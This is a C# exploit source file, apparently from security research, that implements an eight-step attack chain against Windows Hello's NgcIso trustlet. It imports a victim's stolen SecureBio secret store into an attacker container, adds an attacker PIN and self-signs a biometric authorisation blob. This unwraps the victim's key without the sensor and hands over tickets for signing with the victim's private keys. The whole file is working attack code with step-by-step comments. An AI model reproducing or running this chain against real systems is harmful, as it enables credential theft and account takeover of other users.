using PrintForge.Support;
using System;
using System.Text;

namespace PrintForge.Attack {

    //  PrintForge — SecureBio SEK release WITHOUT BioIso.
    //
    //  PrintSwap proved a fingerprint could be enrolled under a victim's SID.
    //  PrintForge proves the same SEK release is reachable with no sensor, no
    //  BioIso, no WbioSrvc, and no physical presence — purely by driving the
    //  NgcIso trustlet RPC interface.  The finding (VULN-PASS2.md, Finding E):
    //  NgcIso's SecureBio authenticate path verifies that SOME VTL1 trustlet
    //  signed (S_bio || nonce_V) under the machine IDK, but never checks the
    //  signer was BioIso — and NgcIso's own AddSecureBioProtector is an
    //  RPC-reachable oracle that produces exactly that signature.
    //
    //   1  s_NgcIsoAddNewContainer            throwaway attacker container
    //   2  read victim Protectors.json        -> bio.secureBioSecretStore.encryptedCbor
    //   3  s_NgcIsoContainerImportBuffer(t=2)  Gap 1  -> victim SS[7], nonce_V tagged +0xC0
    //   4  s_NgcIsoAddProtector(type=1 PIN)    attacker PIN protector
    //   5  s_NgcIsoFinalizeContainer           state 1 -> 2 (in-memory only)
    //   6  s_NgcIsoAuthenticateProtector(PIN)  -> tickets t1 (cache), t2 (tx)
    //   7  s_NgcIsoGetAuthorizationNonce       -> S_bio in NgcIso's global vector
    //      s_NgcIsoAddProtector(type=7)        Gap 2  -> [S_bio||victim_nonce_V||IDK sig]
    //   8  s_NgcIsoAuthenticateProtector(t=7)  Finding E — self-minted blob accepted,
    //                                          victim SEK unwraps, tickets minted over
    //                                          the victim's cache-tier private keys.
    //   (opt) OpenKey + SignHash with a victim key blob, gated on step-8 ticket.
    //   cleanup  s_NgcIsoRemoveContainer       tear down the throwaway container.
    //
    //  Nothing on the machine outside NgcIso is touched.  WbioSrvc, BioIso and
    //  the sensor keep running untouched throughout.
    internal sealed class ForgeChain {

        readonly Options _o;
        readonly VictimArtefacts _victim;
        readonly RPC.INgcIsoOps _ngc;

        static readonly byte[] AttackerPin = Encoding.UTF8.GetBytes("00000000");

        Guid   _attackerContainerId;
        IntPtr _attackerCtx;
        long   _pinCacheTicket, _pinTxTicket;
        byte[] _S_bio16;
        byte[] _authzBlob;

        long   _bioCacheTicket, _bioTxTicket;

        public bool Succeeded { get; private set; }

        //  Exposed for the PRT driver: the attacker container context the
        //  victim's SEK was released into, plus the tickets that redeem the
        //  victim's cache-tier private keys.  The PRT assertion is signed by
        //  SignHash on THIS ctx with THIS ticket.
        public IntPtr AttackerCtx    => _attackerCtx;
        public long   BioCacheTicket => _bioCacheTicket;
        public long   BioTxTicket    => _bioTxTicket;
        public RPC.INgcIsoOps Ngc    => _ngc;

        static void Say(string step, string title, string status)
            => Console.WriteLine($"[*] {step,-5} {title,-34} : {status}");

        static string TrimHex(byte[] b, int head = 4, int tail = 4) {
            if (b == null) return "(null)";
            if (b.Length <= head + tail) return Hex(b, 0, b.Length);
            return Hex(b, 0, head) + ".." + Hex(b, b.Length - tail, tail);
        }
        static string Hex(byte[] b, int off, int len) {
            var sb = new StringBuilder(len * 2);
            for (var i = 0; i < len; i++) sb.Append(b[off + i].ToString("x2"));
            return sb.ToString();
        }

        public ForgeChain(Options o, VictimArtefacts victim) {
            _o = o;
            _victim = victim;
            RPC.NgcIsoOps.Verbose = _o.Verbose;
            _ngc = RPC.OpsFactory.CreateNgcIsoOps();
        }

        public void EmergencyDispose() {
            try {
                if (_attackerCtx != IntPtr.Zero)
                    using (Impersonation.As("LocalService")) {
                        _ngc.RemoveContainer(_attackerCtx);
                        var h = _attackerCtx;
                        _ngc.CloseContainer(ref h);
                        _attackerCtx = IntPtr.Zero;
                    }
            } catch { }
        }

        public void Run() {
            using (Impersonation.As("LocalService")) {

                // 1 — throwaway container
                _attackerContainerId = Guid.NewGuid();
                _attackerCtx = _ngc.AddNewContainer(_attackerContainerId);
                Say("1/8", "Create throwaway container", $"{_attackerContainerId:B}");

                // 2 — victim SecureBio ciphertext (already lifted off disk)
                Say("2/8", "Load victim SecureBio CBOR",
                    $"{_victim.SecureBioSecretStoreCbor.Length} B ({_victim.OwnerName})");

                // 3 — Gap 1: transplant victim SS[7]
                var envelope = JsonToCbor.BuildEncryptedStructEnvelope(_victim.SecureBioSecretStoreCbor);
                _ngc.ImportSecretStore(_attackerCtx, protectorId: 7, envelope);
                Say("3/8", "Import victim SecureBio (Gap 1)", $"envelope {envelope.Length} B -> slot 7 OK");

                // 4 — attacker PIN protector
                var pinBlob = _ngc.AddPinProtector(_attackerCtx, AttackerPin);
                Say("4/8", "Add attacker PIN protector", $"pin-vault blob {pinBlob.Length} B");

                // 5 — finalize (in-memory; no disk artefact)
                _ngc.FinalizeContainer(_attackerCtx, out _, out _);
                Say("5/8", "Finalize attacker container", "state 1 -> 2");

                // 6 — PIN auth mints both tickets
                _ngc.AuthenticatePin(_attackerCtx, AttackerPin, out _pinCacheTicket, out _pinTxTicket);
                Say("6/8", "Authenticate attacker PIN", "two tickets minted");

                // 7 — self-mint the SecureBio authorisation (no BioIso)
                _S_bio16 = _ngc.GetAuthorizationNonce();
                _authzBlob = _ngc.AddSecureBioProtector(
                                 _attackerCtx, _pinCacheTicket, _pinTxTicket, _S_bio16);
                var nonceV = new byte[32];
                Buffer.BlockCopy(_authzBlob, 0x20, nonceV, 0, 32);
                Say("7/8", "Self-mint SecureBio authz (Gap 2)",
                    $"S_bio={TrimHex(_S_bio16)} nonce_V={TrimHex(nonceV)}");

                // 8 — Finding E: feed our own signed blob to the SecureBio auth
                var status = _ngc.AuthenticateSecureBio(
                                 _attackerCtx, _authzBlob, out _bioCacheTicket, out _bioTxTicket);

                if (status == 0 && (_bioCacheTicket != 0 || _bioTxTicket != 0)) {
                    Succeeded = true;
                    Say("8/8", "AuthenticateSecureBio (Finding E)",
                        $"status=0  tickets c={_bioCacheTicket:x} t={_bioTxTicket:x}  <== SEK UNWRAPPED");
                } else {
                    Say("8/8", "AuthenticateSecureBio (Finding E)",
                        $"status=0x{status:x8} c={_bioCacheTicket:x} t={_bioTxTicket:x}  (no unwrap)");
                }

                //  NB: the throwaway container is intentionally NOT removed
                //  here — the PRT driver signs the assertion with SignHash on
                //  this ctx + ticket.  The caller invokes Cleanup() after any
                //  follow-on key use.
            }
        }

        //  Remove the throwaway container.  Call after the PRT step (if any).
        public void Cleanup() {
            if (_attackerCtx == IntPtr.Zero) return;
            try {
                using (Impersonation.As("LocalService")) {
                    _ngc.RemoveContainer(_attackerCtx);
                    var h = _attackerCtx;
                    _ngc.CloseContainer(ref h);
                    _attackerCtx = IntPtr.Zero;
                }
                Say("--", "Cleanup", "throwaway container removed");
            } catch (Exception ex) {
                Say("--", "Cleanup", "removal failed: " + ex.Message);
            }
        }
    }
}
